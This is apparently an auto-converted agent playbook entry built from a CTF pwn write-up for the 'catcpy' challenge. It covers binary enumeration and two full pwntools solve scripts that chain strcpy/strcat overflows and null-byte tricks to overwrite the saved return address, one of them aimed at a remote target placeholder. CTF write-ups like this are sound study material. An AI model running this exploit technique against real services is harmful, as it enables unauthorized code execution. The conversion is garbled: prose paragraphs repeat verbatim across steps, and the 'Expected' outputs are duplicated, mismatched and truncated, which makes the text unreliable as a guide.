---
id: challenge-imported-html-578179
name: Imported HTML (d24190)
description: 41 solves / 148 points Author: @ptr-yudai Overall difficulty for me (From 1-10 stars): ★★★★★★☆☆☆☆
category: pwn
triggers: [imported html, buffer_overflow, unknown, imported, html]
tools: [python, pwntools, gdb, checksec, file]
artifacts: [.gz, .yml, .so]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: siunam321-ctf-writeups-f13c34533237
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Imported HTML

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-f13c34533237.json` (`TECH-D2459C8D11B4BAC2`)
**Source validation:** `imported`

## When to use

- Imported HTML
- buffer_overflow
- Unknown

## Steps

### 1. Enumeration

In this challenge, we can download a file: catcpy/catcpy: As we can see, catcpy is a 64-bit ELF executable binary. Memory protection: RELRO: Partial RELRO, which means the GOT table can be overwritten Stack: No canary, which means we don't need to worry about leaking the canary NX: NX enabled, which means the stack is not executable PIE: No PIE, which means the base address is fixed (0x400000) Let's try to run the binary to have a high-level overview of this challenge! In here, we can perform st

```bash
┌[siunam♥Mercury]-(~/ctf/AlpacaHack-Round-6-(Pwn)/catcpy)-[2024.11.04|13:32:05(HKT)]
└> file catcpy.tar.gz
catcpy.tar.gz: gzip compressed data, from Unix, original size modulo 2^32 30720
┌[siunam♥Mercury]-(~/ctf/AlpacaHack-Round-6-(Pwn)/catcpy)-[2024.11.04|13:32:10(HKT)]
└> tar xvfz catcpy.tar.gz
catcpy/
catcpy/Dockerfile
catcpy/main.c
catcpy/catcpy
catcpy/compose.yml
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/AlpacaHack-Round-6-(Pwn)/catcpy/catcpy)-[2024.11.04|13:32:39(HKT)] └> pwn checksec ./catcpy [...] Arch: amd64-64-little RELRO: Partial RELRO Stack: No canary found NX: NX enabled PIE: No PIE (0x400000) ... char g_buf[0x100]; [...] void get_data() { printf("Data: "); fgets(g_buf, sizeof(g_buf), stdin); } [...] int main() { int choice; char buf[0x100]; [...] while (1) { printf("> "); if (scanf("%d%*c", &choice) != 1) return 1; switch (choice) { case 1: get_data(); strcpy(b

### 2. Enumeration (command 2)

In this challenge, we can download a file: catcpy/catcpy: As we can see, catcpy is a 64-bit ELF executable binary. Memory protection: RELRO: Partial RELRO, which means the GOT table can be overwritten Stack: No canary, which means we don't need to worry about leaking the canary NX: NX enabled, which means the stack is not executable PIE: No PIE, which means the base address is fixed (0x400000) Let's try to run the binary to have a high-level overview of this challenge! In here, we can perform st

```bash
┌[siunam♥Mercury]-(~/ctf/AlpacaHack-Round-6-(Pwn)/catcpy)-[2024.11.04|13:32:12(HKT)]
└> cd catcpy
┌[siunam♥Mercury]-(~/ctf/AlpacaHack-Round-6-(Pwn)/catcpy/catcpy)-[2024.11.04|13:32:37(HKT)]
└> file catcpy
catcpy: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, BuildID[sha1]=33f04f4bd45554ad7f1e9136aabe4bfceb98e814, for GNU/Linux 3.2.0, not stripped
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/AlpacaHack-Round-6-(Pwn)/catcpy/catcpy)-[2024.11.04|13:32:39(HKT)] └> pwn checksec ./catcpy [...] Arch: amd64-64-little RELRO: Partial RELRO Stack: No canary found NX: NX enabled PIE: No PIE (0x400000) ... char g_buf[0x100]; [...] void get_data() { printf("Data: "); fgets(g_buf, sizeof(g_buf), stdin); } [...] int main() { int choice; char buf[0x100]; [...] while (1) { printf("> "); if (scanf("%d%*c", &choice) != 1) return 1; switch (choice) { case 1: get_data(); strcpy(b

### 3. Enumeration (command 3)

In this challenge, we can download a file: catcpy/catcpy: As we can see, catcpy is a 64-bit ELF executable binary. Memory protection: RELRO: Partial RELRO, which means the GOT table can be overwritten Stack: No canary, which means we don't need to worry about leaking the canary NX: NX enabled, which means the stack is not executable PIE: No PIE, which means the base address is fixed (0x400000) Let's try to run the binary to have a high-level overview of this challenge! In here, we can perform st

```bash
┌[siunam♥Mercury]-(~/ctf/AlpacaHack-Round-6-(Pwn)/catcpy/catcpy)-[2024.11.04|13:34:22(HKT)]
└> ./catcpy
1. strcpy
2. strcat
>
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/AlpacaHack-Round-6-(Pwn)/catcpy/catcpy)-[2024.11.04|13:32:39(HKT)] └> pwn checksec ./catcpy [...] Arch: amd64-64-little RELRO: Partial RELRO Stack: No canary found NX: NX enabled PIE: No PIE (0x400000) ... char g_buf[0x100]; [...] void get_data() { printf("Data: "); fgets(g_buf, sizeof(g_buf), stdin); } [...] int main() { int choice; char buf[0x100]; [...] while (1) { printf("> "); if (scanf("%d%*c", &choice) != 1) return 1; switch (choice) { case 1: get_data(); strcpy(b

### 4. Exploitation

To debug it more effectively, I'll be using pwntools: When we run this, we can see the following: As we can see, function win address is 3 bytes long. However, the RIP contains other bytes. Hmm... Are there methods to remove those annoying bytes? Yes we can! Since strcpy and strcat are null-terminate, we can use null byte to remove those bytes like this: Armed with the above information, we can write a Python solve script to read the flag! solve.py Flag: Alpaca{4_b4sic_func_but_n0t_4_b4s1c_3xp10

```python
#!/usr/bin/env python3
from pwn import *

binaryPath = './catcpy'
elf = context.binary = ELF(binaryPath)
p = process(binaryPath)

# main+263: mov eax, 0x0
gdbScript = '''
b *main+263
'''
gdb.attach(p, gdbscript=gdbScript)

def strcpy(payload):
 p.sendlineafter(b'> ', b'1')
 p.sendlineafter(b'Data: ', payload)

def strcat(payload):
 p.sendlineafter(b'> ', b'2')
 p.sendlineafter(b'Data: ', payload)

def returnToOverflow():
 p.sendlineafter(b'> ', b'Z')

# overflow the stack up to the rip
offset1 = 0x100 - 1
PADDING1 = b'A' * offset1
strcpy(PADDING1)
offset2 = 24
PADDING2 = b'A' * offset2
strcat(PADDING2)

WIN = elf.symbols['win']
log.success('win symbol address: %s', hex(WIN))

payload = flat(
 b'B' * 11,
 WIN
)
strcat(payload)

returnToOverflow()
p.interactive()
```

**Expected:** gef➤ c Continuing. Program received signal SIGSEGV, Segmentation fault. 0x00007f4000401256 in ?? () [...] ──────────────────────────────────────────────────── code:x86:64 ──── [...] [!] Cannot access memory at address 0x7f4000401256 [...] ... ┌[siunam♥Mercury]-(~/ctf/AlpacaHack-Round-6-(Pwn)/catcpy/catcpy)-[2024.11.04|15:40:27(HKT)] └> python3 solve.py [...] [+] win symbol address: 0x401256 [...] <REDACTED_FLAG>

### 5. Exploitation (command 2)

To debug it more effectively, I'll be using pwntools: When we run this, we can see the following: As we can see, function win address is 3 bytes long. However, the RIP contains other bytes. Hmm... Are there methods to remove those annoying bytes? Yes we can! Since strcpy and strcat are null-terminate, we can use null byte to remove those bytes like this: Armed with the above information, we can write a Python solve script to read the flag! solve.py Flag: Alpaca{4_b4sic_func_but_n0t_4_b4s1c_3xp10 Documented artifact: Original: 0x00007ffff7de8200 | v Input BBBBB\x00: 0x0000004242424242 | v Input BBBB\x00: 0x0000000042424242 | v Input BBB\x00: 0x0000000000424242

**Expected:** gef➤ c Continuing. Program received signal SIGSEGV, Segmentation fault. 0x00007f4000401256 in ?? () [...] ──────────────────────────────────────────────────── code:x86:64 ──── [...] [!] Cannot access memory at address 0x7f4000401256 [...] ... ┌[siunam♥Mercury]-(~/ctf/AlpacaHack-Round-6-(Pwn)/catcpy/catcpy)-[2024.11.04|15:40:27(HKT)] └> python3 solve.py [...] [+] win symbol address: 0x401256 [...] <REDACTED_FLAG>

### 6. Exploitation (command 3)

To debug it more effectively, I'll be using pwntools: When we run this, we can see the following: As we can see, function win address is 3 bytes long. However, the RIP contains other bytes. Hmm... Are there methods to remove those annoying bytes? Yes we can! Since strcpy and strcat are null-terminate, we can use null byte to remove those bytes like this: Armed with the above information, we can write a Python solve script to read the flag! solve.py Flag: Alpaca{4_b4sic_func_but_n0t_4_b4s1c_3xp10

```python
#!/usr/bin/env python3
from pwn import *

binaryPath = './catcpy'
elf = context.binary = ELF(binaryPath)
# p = process(binaryPath)
p = remote('{target_ip}', 13997)

gdbScript = '''
b *main+130
c
c
c
'''
# gdb.attach(p, gdbscript=gdbScript)

def strcpy(payload):
 p.sendlineafter(b'> ', b'1')
 p.sendlineafter(b'Data: ', payload)

def strcat(payload):
 p.sendlineafter(b'> ', b'2')
 p.sendlineafter(b'Data: ', payload)

def returnToOverflow():
 p.sendlineafter(b'> ', b'Z')

WIN = elf.symbols['win']
log.success('win symbol address: %s', hex(WIN))

# overflow the stack up to the rip
offset1 = 0x100 - 1
PADDING1 = b'A' * offset1
strcpy(PADDING1)
offset2 = 24
PADDING2 = b'A' * offset2
strcat(PADDING2)

# memory dump:
# 0x7fffffffd970: 0x4141414141414141 0x4141414141414141
# 0x7fffffffd980: 0x0a41414141414141 0x00007ffff7de8200
# rip = 0x00007ffff7de8200

# now we're deleting the previous rip via strcat payload's null byte
payload = flat(
 b'B' * 16,
 b'\x00' # delete the 6th byte
)
strcat(payload)

# memory dump:
# 0x7fffffffd970: 0x4141414141414141 0x4141414141414141
# 0x7fffffffd980: 0x0a41414141414141 0x0000004242424242
# rip = 0x0000004242424242

payload = flat(
 b'B' * 15,
 b'\x00' # delete the 5th byte
)
strcat(payload)

# memory dump:
# 0x7fffffffd970: 0x4141414141414141 0x4242420241414141
# 0x7fffffffd980: 0x4242424242424242 0x0000000042424242
# rip = 0x0000000042424242

payload = flat(
 b'B' * 14,
 b'\x00' # delete the 4th byte
)
strcat(payload)

# memory dump:
# 0x7fffffffd970: 0x4141414141414141 0x4242420241414141
# 0x7fffffffd980: 0x4242424242424242 0x0000000000424242
# rip = 0x0000000000424242

# now the stack is aligned, we can overwrite the rip with the win symbol address
payload = flat(
 b'C' * 11,
 WIN
)
strcat(payload)

# memory dump:
# 0x7fffffffd970: 0x4141414141414141 0x4242420241414141
# 0x7fffffffd980: 0x4242424242424242 0x0000000000401256
# rip = 0x0000000000401256

# return to trigger our overwritten rip address
returnToOverflow()
p.interactive()
```

**Expected:** gef➤ c Continuing. Program received signal SIGSEGV, Segmentation fault. 0x00007f4000401256 in ?? () [...] ──────────────────────────────────────────────────── code:x86:64 ──── [...] [!] Cannot access memory at address 0x7f4000401256 [...] ... ┌[siunam♥Mercury]-(~/ctf/AlpacaHack-Round-6-(Pwn)/catcpy/catcpy)-[2024.11.04|15:40:27(HKT)] └> python3 solve.py [...] [+] win symbol address: 0x401256 [...] <REDACTED_FLAG>

## Placeholders to review

`HKT`, `LSB`, `SYSV`, `GNU`, `PADDING1`, `PADDING2`, `WIN`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
